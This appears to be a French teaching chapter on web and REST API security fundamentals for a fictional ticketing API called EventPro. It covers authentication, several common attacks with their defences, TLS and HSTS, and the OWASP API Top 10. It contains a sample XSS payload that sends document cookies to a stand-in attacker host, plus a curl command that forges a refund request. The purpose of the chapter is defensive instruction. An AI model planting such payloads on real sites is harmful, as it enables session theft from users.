# Chapitre 1 — Fondamentaux de la sécurité Web

> Projet **EventPro API** — plateforme de billetterie événementielle.
> Objectif : comprendre les concepts de base de la sécurité Web et les menaces qui pèsent sur une API REST.

---

## 1.1. Authentification et autorisation

| Notion | Question posée | Exemple EventPro |
|---|---|---|
| **Authentification** | *Qui es-tu ?* | Le client envoie `client` / `Client@123`, le serveur vérifie l'identité. |
| **Autorisation** | *Qu'as-tu le droit de faire ?* | Un `CLIENT` peut réserver, mais ne peut pas créer un événement. |

L'authentification vient **toujours avant** l'autorisation : on ne peut pas décider des droits d'un utilisateur inconnu.

### HTTP 401 vs HTTP 403

| Code | Nom | Signification | Exemple |
|---|---|---|---|
| **401** | Unauthorized | Non authentifié : identifiants absents ou invalides. | `POST /api/v1/events` sans header `Authorization`. |
| **403** | Forbidden | Authentifié mais **non autorisé**. | Un `CLIENT` appelle `POST /api/v1/events`. |

> Un 401 doit s'accompagner du header `WWW-Authenticate` (challenge). Un 403 ne sert à rien de le renvoyer en boucle : se réauthentifier ne change rien.

### Rôles, permissions et authorities

- **Permission** : droit atomique (`EVENT_CREATE`, `TICKET_VALIDATE`).
- **Rôle** : regroupement de permissions lié à un profil (`ADMIN`, `CLIENT`).
- **Authority** (Spring Security) : chaîne de caractères représentant un droit accordé à l'utilisateur. Un rôle est une authority avec le préfixe `ROLE_` (voir chapitre 2).

### Principe du moindre privilège

Chaque utilisateur, service ou composant ne reçoit **que** les droits strictement nécessaires.

- Un agent de contrôle valide des billets, mais ne crée pas d'événements.
- Un organisateur n'a pas accès au dashboard d'administration.
- Toute route non déclarée est **refusée par défaut** (`anyRequest().authenticated()`, voire `denyAll()`).

---

## 1.2. Principales attaques Web

### Brute Force

- **Définition** : essai systématique de mots de passe jusqu'à trouver le bon.
- **Principe** : script qui envoie des milliers de combinaisons sur l'endpoint protégé.
- **Exemple EventPro** : tester des mots de passe courants sur le compte `admin` via `curl -u admin:xxx`.
- **Risques** : prise de contrôle de comptes, y compris administrateur.
- **Protections** : mots de passe forts, BCrypt (volontairement lent), verrouillage temporaire du compte, *rate limiting*, délais progressifs, journalisation et alertes, MFA.

### Cross-Site Scripting (XSS)

- **Définition** : injection de script malveillant dans une page vue par d'autres utilisateurs.
- **Principe** : une donnée non filtrée est restituée telle quelle dans le navigateur.
- **Exemple EventPro** : un organisateur saisit comme description d'événement `<script>fetch('https://evil.tld?c='+document.cookie)</script>` ; le script s'exécute chez chaque visiteur du catalogue.
- **Risques** : vol de session, de jetons, actions au nom de la victime.
- **Protections** : encodage de sortie, validation des entrées (`@Valid`), *Content-Security-Policy*, cookies `HttpOnly`, ne pas stocker de jetons dans `localStorage` sans précaution.

### Cross-Site Request Forgery (CSRF)

- **Définition** : forcer le navigateur d'un utilisateur connecté à envoyer une requête non voulue.
- **Principe** : le navigateur joint **automatiquement** les cookies de session à toute requête vers le site cible.
- **Exemple EventPro** : une page piégée déclenche `POST /api/v1/refunds` pendant que le client est connecté par cookie de session.
- **Risques** : paiements, remboursements ou annulations non souhaités.
- **Protections** : jeton CSRF (Synchronizer Token), cookies `SameSite`, vérification de l'en-tête `Origin`. Sans cookie d'authentification (API stateless), le risque disparaît (voir chapitre 5).

### Session Fixation

- **Définition** : l'attaquant impose à la victime un identifiant de session qu'il connaît déjà.
- **Principe** : la victime se connecte avec cet identifiant ; si le serveur ne le renouvelle pas, l'attaquant partage la session authentifiée.
- **Exemple EventPro** : lien contenant un `JSESSIONID` choisi par l'attaquant.
- **Risques** : usurpation de compte.
- **Protections** : régénération de l'identifiant à la connexion (`changeSessionId`, activé par défaut dans Spring Security), cookies `HttpOnly`/`Secure`, pas d'identifiant dans l'URL.

### Session Hijacking

- **Définition** : vol d'un identifiant de session valide.
- **Principe** : interception réseau, XSS ou poste compromis.
- **Exemple EventPro** : sur un Wi-Fi public en HTTP, copie du cookie `JSESSIONID` d'un organisateur.
- **Risques** : l'attaquant agit comme la victime sans connaître son mot de passe.
- **Protections** : HTTPS + HSTS, `HttpOnly`, `Secure`, `SameSite`, durée de vie courte, invalidation au logout.

### Broken Object Level Authorization (BOLA)

- **Définition** : accès à l'objet d'un autre utilisateur en changeant simplement un identifiant dans la requête. Première vulnérabilité de l'OWASP API Security Top 10.
- **Principe** : le serveur vérifie le **rôle** mais pas la **propriété** de l'objet.
- **Exemple EventPro** : `GET /api/v1/reservations/42` renvoie la réservation d'un autre client, simplement parce que `42` est un identifiant valide.
- **Risques** : fuite de données personnelles, de paiements, de billets.
- **Protections** : vérifier la propriété à chaque accès (`@PreAuthorize("@reservationSecurity.isOwner(#id, authentication)")`), filtrer les requêtes par utilisateur connecté, identifiants non devinables (UUID).

> **Important** : le rôle `CLIENT` autorisé sur `/api/v1/reservations/**` ne suffit pas. Sans contrôle de propriété, EventPro reste vulnérable au BOLA.

---

## 1.3. Sécurité des communications

### HTTPS et TLS

- **HTTP** envoie tout en clair. **HTTPS** = HTTP à l'intérieur d'un tunnel **TLS** (Transport Layer Security).
- TLS apporte trois garanties :

| Propriété | Signification |
|---|---|
| **Confidentialité** | Personne sur le réseau ne peut lire les données (chiffrement). |
| **Intégrité** | Les données ne peuvent pas être modifiées sans que cela soit détecté. |
| **Authenticité** | Le certificat prouve que l'on parle bien au bon serveur. |

### HSTS (HTTP Strict Transport Security)

Header `Strict-Transport-Security: max-age=31536000; includeSubDomains` : le navigateur refuse ensuite tout accès en HTTP pour ce domaine, ce qui bloque les attaques de type *downgrade* / *SSL stripping*. Spring Security l'ajoute automatiquement sur les réponses HTTPS.

### Pourquoi HTTPS est indispensable pour HTTP Basic

Basic envoie `username:password` en **Base64**, qui n'est **pas** un chiffrement. Sans TLS, toute personne qui observe le trafic récupère le mot de passe en clair (démonstration au chapitre 4).

---

## 1.4. Sécurité des API REST

### Le frontend ne peut pas protéger le backend

Cacher un bouton dans Angular n'empêche rien : l'API est appelable directement.

```bash
# Aucun frontend nécessaire : n'importe qui peut forger la requête
curl -X POST http://localhost:8081/api/v1/refunds \
  -H "Content-Type: application/json" -d '{"paymentId": 1}'
```

Postman, cURL ou un script contournent complètement les contrôles de l'interface. **Toute règle de sécurité doit être appliquée côté serveur.**

### OWASP API Security Top 10 (édition 2023)

| # | Vulnérabilité | Lien avec EventPro |
|---|---|---|
| API1 | Broken Object Level Authorization | Lire la réservation d'un autre client. |
| API2 | Broken Authentication | Absence de limite de tentatives, mots de passe faibles. |
| API3 | Broken Object Property Level Authorization | Un client modifie le champ `prix` ou `role` dans le JSON. |
| API4 | Unrestricted Resource Consumption | Pas de limite de requêtes ni de pagination. |
| API5 | Broken Function Level Authorization | Un `CLIENT` appelle `POST /events`. |
| API6 | Unrestricted Access to Sensitive Business Flows | Achat massif de billets par des bots. |
| API7 | Server Side Request Forgery | Un champ URL pousse le serveur à appeler un service interne. |
| API8 | Security Misconfiguration | CORS `*`, Swagger ouvert en production, stack traces. |
| API9 | Improper Inventory Management | Anciennes versions d'API oubliées. |
| API10 | Unsafe Consumption of APIs | Confiance aveugle envers un fournisseur de paiement. |

### Defense in Depth (défense en profondeur)

Plusieurs couches indépendantes, de sorte que la chute d'une seule ne compromette pas tout :

1. Réseau : HTTPS, pare-feu, *rate limiting*.
2. Authentification : mots de passe hachés, MFA.
3. Autorisation : règles d'URL **et** `@PreAuthorize` par méthode.
4. Validation des entrées : Bean Validation, requêtes paramétrées (JPA).
5. Données : chiffrement au repos, DTO (pas d'entités exposées), pas de secrets dans le code.
6. Supervision : journaux d'audit, alertes.

---

## Sources

- OWASP, *API Security Top 10 — 2023* : https://owasp.org/API-Security/
- OWASP, *Cheat Sheet Series* (Authentication, Session Management, CSRF Prevention) : https://cheatsheetseries.owasp.org/
- Spring Security Reference : https://docs.spring.io/spring-security/reference/
- RFC 9110 (HTTP Semantics), RFC 8446 (TLS 1.3), RFC 6797 (HSTS)
